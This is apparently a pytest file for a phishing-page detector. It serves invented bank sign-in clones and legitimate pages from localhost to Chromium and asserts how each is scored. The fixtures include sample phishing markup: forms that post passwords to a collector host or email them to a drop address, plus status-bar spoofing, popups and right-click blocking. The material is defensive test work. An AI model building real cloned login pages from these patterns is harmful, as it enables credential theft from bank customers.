"""Copied-page checks in a real browser, on invented pages served from this
machine over HTTPS. Every host name, the bank's included, is made up and
mapped to 127.0.0.1 inside Chromium, so nothing leaves the machine. Skipped
where Chromium isn't installed, like the other browser tests. Needs openssl
for the test certificate."""

import asyncio
import shutil
import ssl
import subprocess
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

import pytest

from threadline import copied_page, sandbox

BANK = "maplecrestbank.test"
# A real 1x1 PNG, drawn at logo size by the pages.
PNG = bytes.fromhex(
    "89504e470d0a1a0a0000000d4948445200000001000000010806000000"
    "1f15c4890000000d49444154789c6360000002000154a24f5d0000000049454e44ae426082")


def _pages(port):
    bank = f"https://www.{BANK}:{port}"
    form = '<form action="{}" method="post"><input name="user"><input type="password" ' \
           'name="pass"><button>Sign in</button></form>'
    return {
        # A copy of the bank's sign-in that sends what is typed to another site.
        "/clone-post": (
            "<html><head><title>Maplecrest Bank | Sign in</title></head>"
            "<body oncontextmenu='return false'><h1>Welcome back</h1>"
            + form.format(f"https://collector.test:{port}/next.php") + "</body></html>"),
        # A copy that still shows the bank's real logo and icon from the bank.
        "/clone-logo": (
            f"<html><head><title>Account check</title><link rel='icon' href='{bank}/favicon.ico'>"
            "</head><body>"
            f"<img src='{bank}/logo.png' alt='Maplecrest Bank logo' width='160' height='40'>"
            "<p>Confirm your details to keep your account open.</p>"
            + form.format("") + "</body></html>"),
        # Every trick at once: emails the password, pops up, hides link addresses.
        "/clone-tricks": (
            "<html><head><title>Maplecrest Bank</title></head><body>"
            f"<a href='https://x.test/' onmouseover=\"window.status='{bank}';return true\">help</a>"
            + form.format("mailto:drop@collector.test")
            + f"<script>window.open('https://ads.collector.test:{port}/ad')</script></body></html>"),
        # The bank's own page on its own site.
        "/signin": (
            "<html><head><title>Maplecrest Bank | Sign in</title>"
            "<link rel='icon' href='/favicon.ico'><link rel='stylesheet' href='/site.css'></head>"
            "<body><img src='/logo.png' alt='Maplecrest Bank logo' width='160' height='40'>"
            + form.format(f"https://login.{BANK}:{port}/session") + "</body></html>"),
        # A small business's staff login that posts to its own site, with the
        # bank's pay button script and a "Sign in with" line.
        "/staff": (
            "<html><head><title>Harbor Cafe staff login</title>"
            f"<script src='{bank}/pay.js'></script></head><body>"
            "<img src='/cafe-logo.png' alt='Harbor Cafe logo' width='120' height='40'>"
            + form.format(f"https://www.harborcafe.test:{port}/login")
            + "<p>Sign in with Maplecrest Bank</p>"
            "<img src='/pixel.gif' width='1' height='1' alt=''></body></html>"),
        # A credit union whose name contains the bank's, with a robot-check
        # frame, a sign-in handed to its banking vendor, and the bank's
        # trackers that never load. A real bank; nothing may fire.
        "/credit-union": (
            "<html><head><title>Maplecrest Bank Community Credit Union | Online Banking"
            "</title></head><body>"
            "<img src='/cu-logo.png' alt='Maplecrest Bank Community Credit Union logo' "
            "width='180' height='50'>"
            + form.format(f"https://mbccu.bankvendor.test:{port}/auth")
            + f"<iframe src='https://robots.check.test:{port}/frame' width='300' height='80'>"
            "</iframe>"
            f"<img src='{bank}/t.gif?id=1' width='1' height='1' alt=''>"
            f"<img src='{bank}/t.gif?id=2' style='display:none' alt=''>"
            f"<img src='{bank}/badge.png' alt='We accept Maplecrest Bank' width='90' height='30'>"
            "</body></html>"),
    }


@pytest.fixture(scope="module")
def visits(tmp_path_factory):
    """Each page's result and how long the copied-page read took, from one browser."""
    if not sandbox._PLAYWRIGHT_AVAILABLE:
        pytest.skip("playwright isn't installed here")
    assert shutil.which("openssl"), "needs openssl for the test certificate"
    folder = tmp_path_factory.mktemp("tls")
    key, cert = folder / "key.pem", folder / "cert.pem"
    subprocess.run(["openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes", "-days", "1",
                    "-subj", "/CN=localhost", "-keyout", str(key), "-out", str(cert)],
                   check=True, capture_output=True)
    asked: list = []

    class Server(BaseHTTPRequestHandler):
        def do_GET(self):
            asked.append((self.headers.get("Host", "").split(":")[0], self.path))
            page = pages.get(self.path)
            body, kind = (page.encode(), "text/html") if page else (
                (PNG, "image/png") if self.path.endswith(".png") else (b"", "text/plain"))
            self.send_response(200)
            self.send_header("Content-Type", kind)
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, *args):
            pass

    server = ThreadingHTTPServer(("127.0.0.1", 0), Server)
    tls = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    tls.minimum_version = ssl.TLSVersion.TLSv1_2
    tls.load_cert_chain(cert, key)
    server.socket = tls.wrap_socket(server.socket, server_side=True)
    port = server.server_port
    pages = _pages(port)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    patch = pytest.MonkeyPatch()
    patch.setattr(sandbox, "host_problem", lambda host: "")
    patch.setitem(copied_page.BRAND_DOMAINS, BANK, "maplecrest")
    patch.setitem(copied_page.DISPLAY_NAMES, "maplecrest", ("Maplecrest Bank",))
    hosts = {"/clone-post": "maplecrest-online.test", "/clone-logo": "maplecrest-help.test",
             "/clone-tricks": "maplecrest-alerts.test", "/signin": "www." + BANK,
             "/staff": "staff.harborcafe.test", "/credit-union": "www.mbccu.test"}

    async def run():
        async with sandbox.async_playwright() as playwright:
            try:
                browser = await playwright.chromium.launch(
                    args=["--host-resolver-rules=MAP * 127.0.0.1"])
            except sandbox.PlaywrightError:
                return None
            results = {}
            for path, host in hosts.items():
                results[path] = await sandbox.detonate(
                    f"https://{host}:{port}{path}", 15000, browser=browser)
            await browser.close()
            return results

    try:
        results = asyncio.run(run())
    finally:
        patch.undo()
        server.shutdown()
        server.server_close()
    if results is None:
        pytest.skip("Chromium isn't installed here")
    return results, asked


def _words(result):
    return " ".join(result["copied_signs"])


def test_every_request_stayed_on_this_machine(visits):
    results, asked = visits
    assert all(not r["error"] for r in results.values()), {p: r["error"] for p, r in results.items()}
    assert ("www." + BANK, "/logo.png") in asked    # the made-up bank host reached us


def test_a_cloned_login_that_posts_elsewhere(visits, monkeypatch):
    monkeypatch.setitem(copied_page.BRAND_DOMAINS, BANK, "maplecrest")
    monkeypatch.setitem(copied_page.DISPLAY_NAMES, "maplecrest", ("Maplecrest Bank",))
    result = visits[0]["/clone-post"]
    assert result["form_targets"] == ["collector.test"]
    assert result["brand_named"] == ["title maplecrest"]
    assert result["inspection_tricks"] == ["right_click"]
    assert "another site, collector.test" in _words(result)
    assert "right-click" in _words(result)
    assert result["threat_level"] == "suspicious"
    assert sandbox.sandbox_finding(result, "x").title.startswith(
        "Landing page imitates Maplecrest Bank")


def test_a_copy_that_loads_the_real_logo_from_the_bank(visits):
    result = visits[0]["/clone-logo"]
    assert sorted(result["brand_assets"]) == [f"icon www.{BANK}", f"image www.{BANK}"]
    assert result["brand_named"] == ["logo maplecrest"]
    assert result["form_targets"] == [""]
    assert "own logo, pictures or styles straight from www." + BANK in _words(result)
    assert result["threat_level"] == "suspicious"


def test_a_copy_with_every_trick_is_malicious(visits):
    result = visits[0]["/clone-tricks"]
    assert result["form_targets"] == ["mailto:"]
    assert set(result["inspection_tricks"]) == {"status_bar", "popup"}
    assert "by email" in _words(result) and "pop-up" in _words(result)
    assert result["threat_level"] == "malicious"


def test_the_bank_on_its_own_site_is_clear(visits):
    result = visits[0]["/signin"]
    assert result["has_password_field"]
    assert result["brand_named"] == ["title maplecrest", "logo maplecrest"]
    assert result["copied_signs"] == [] and result["threat_level"] == "none"


def test_a_small_business_login_on_its_own_site_is_clear(visits):
    result = visits[0]["/staff"]
    assert result["has_password_field"] and result["form_targets"] == [""]
    assert result["brand_assets"] == [f"script www.{BANK}"]
    assert result["brand_named"] == []
    assert result["copied_signs"] == [] and result["threat_level"] == "none"


def test_a_credit_union_named_like_the_bank_with_a_vendor_login_is_clear(visits):
    result = visits[0]["/credit-union"]
    assert result["has_password_field"] and result["iframe_count"] == 1
    assert result["brand_named"] == []
    assert result["form_targets"] == ["mbccu.bankvendor.test"]
    assert result["brand_assets"] == [f"image www.{BANK}"]     # the badge, not the trackers
    assert result["copied_signs"] == [] and result["threat_level"] == "none"
